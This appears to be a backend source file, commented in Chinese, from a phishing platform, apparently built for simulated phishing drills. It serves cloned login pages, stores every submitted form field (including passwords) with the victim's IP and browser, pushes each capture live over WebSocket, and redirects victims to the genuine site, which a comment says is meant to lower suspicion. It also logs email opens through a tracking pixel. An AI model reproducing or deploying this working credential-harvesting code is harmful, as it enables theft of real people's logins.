"""钓鱼页面托管运行时（公开访问，无需认证）：

- GET  /phish/{slug}          提供克隆落地页
- POST /phish/{slug}/submit   表单捕获 → 入库 → WebSocket 广播 → 跳转真实站点
- GET  /track/open.gif        邮件打开追踪像素
"""

from fastapi import APIRouter, Request, UploadFile
from fastapi.responses import HTMLResponse, RedirectResponse, Response
from sqlalchemy.orm import Session

from ..config import settings
from ..database import SessionLocal
from ..models import Campaign, CloneSite, Credential, Event
from ..pages import render_login_page
from ..ratelimit import mark_seen, seen_recently
from ..schemas import cred_to_dict
from ..ws import ws_manager

router = APIRouter(tags=["钓鱼托管"])

# 1x1 透明 GIF
PIXEL = bytes.fromhex(
    "47494638396101000100800000000000ffffff21f90401000000002c00000000010001000002024401003b"
)


def _parse_ua(ua: str) -> str:
    """简化浏览器标识，用于审计记录。"""
    if not ua:
        return ""
    if "Edg" in ua:
        return "Edge"
    if "Chrome" in ua:
        return "Chrome"
    if "Firefox" in ua:
        return "Firefox"
    if "Safari" in ua:
        return "Safari"
    return ua[:64]


@router.get("/phish/{slug}", response_class=HTMLResponse)
def serve_page(slug: str, request: Request):
    db: Session = SessionLocal()
    try:
        site = db.query(CloneSite).filter(CloneSite.slug == slug, CloneSite.status == "已发布").first()
        if not site:
            return HTMLResponse("<h1>404 Not Found</h1>", status_code=404)
        # 防刷：同一 IP+slug 在 10 分钟内只计一次访问
        ip = request.client.host if request.client else ""
        visit_key = f"visit:{ip}:{slug}"
        if not seen_recently(visit_key, window_sec=600):
            site.visits += 1
            mark_seen(visit_key)
            db.commit()
        html = site.html or render_login_page(site.name, site.slug)
        return HTMLResponse(html)
    finally:
        db.close()


@router.post("/phish/{slug}/submit")
async def capture(slug: str, request: Request):
    db: Session = SessionLocal()
    try:
        site = db.query(CloneSite).filter(CloneSite.slug == slug).first()
        if not site:
            return HTMLResponse("<h1>404 Not Found</h1>", status_code=404)

        form = await request.form()
        # 处理 UploadFile 类型字段，避免序列化失败
        payload = {k: (v.filename if isinstance(v, UploadFile) else v) for k, v in form.items()}
        ip = request.client.host if request.client else ""
        ua = request.headers.get("user-agent", "")

        # 反查关联的进行中演练，凭据归属 + 写 submitted 事件
        campaign = db.query(Campaign).filter(
            Campaign.site_id == site.id, Campaign.status == "进行中"
        ).first()
        campaign_id = campaign.id if campaign else None
        user_email = payload.get("username") or payload.get("email") or ""

        cred = Credential(
            site_id=site.id,
            campaign_id=campaign_id,
            payload=payload,
            ip=ip,
            ua=ua,
            geo="内网/本地",
        )
        db.add(cred)
        if campaign_id:
            db.add(Event(
                campaign_id=campaign_id,
                user_email=user_email,
                event="submitted",
                ip=ip,
                browser=_parse_ua(ua),
            ))
        db.commit()
        db.refresh(cred)
        await ws_manager.broadcast(cred_to_dict(cred, site.name))
        # 跳转到真实官网，降低警觉
        return RedirectResponse(settings.REDIRECT_AFTER_SUBMIT, status_code=303)
    finally:
        db.close()


@router.get("/track/open.gif")
def track_open(request: Request, c: int = 0, u: str = ""):
    """邮件打开追踪像素：?c=campaign_id&u=email

    去重：同一 (campaign_id, email) 仅记录一次 opened 事件，避免刷新/转发刷量。
    """
    db: Session = SessionLocal()
    try:
        if c and u:
            dedup_key = f"opened:{c}:{u}"
            if not seen_recently(dedup_key, window_sec=86400):  # 24h 内不重复
                ip = request.client.host if request.client else ""
                ua = request.headers.get("user-agent", "")
                db.add(Event(
                    campaign_id=c, user_email=u, event="opened",
                    ip=ip, browser=_parse_ua(ua),
                ))
                mark_seen(dedup_key)
                db.commit()
    finally:
        db.close()
    return Response(content=PIXEL, media_type="image/gif",
                    headers={"Cache-Control": "no-store, no-cache, must-revalidate"})
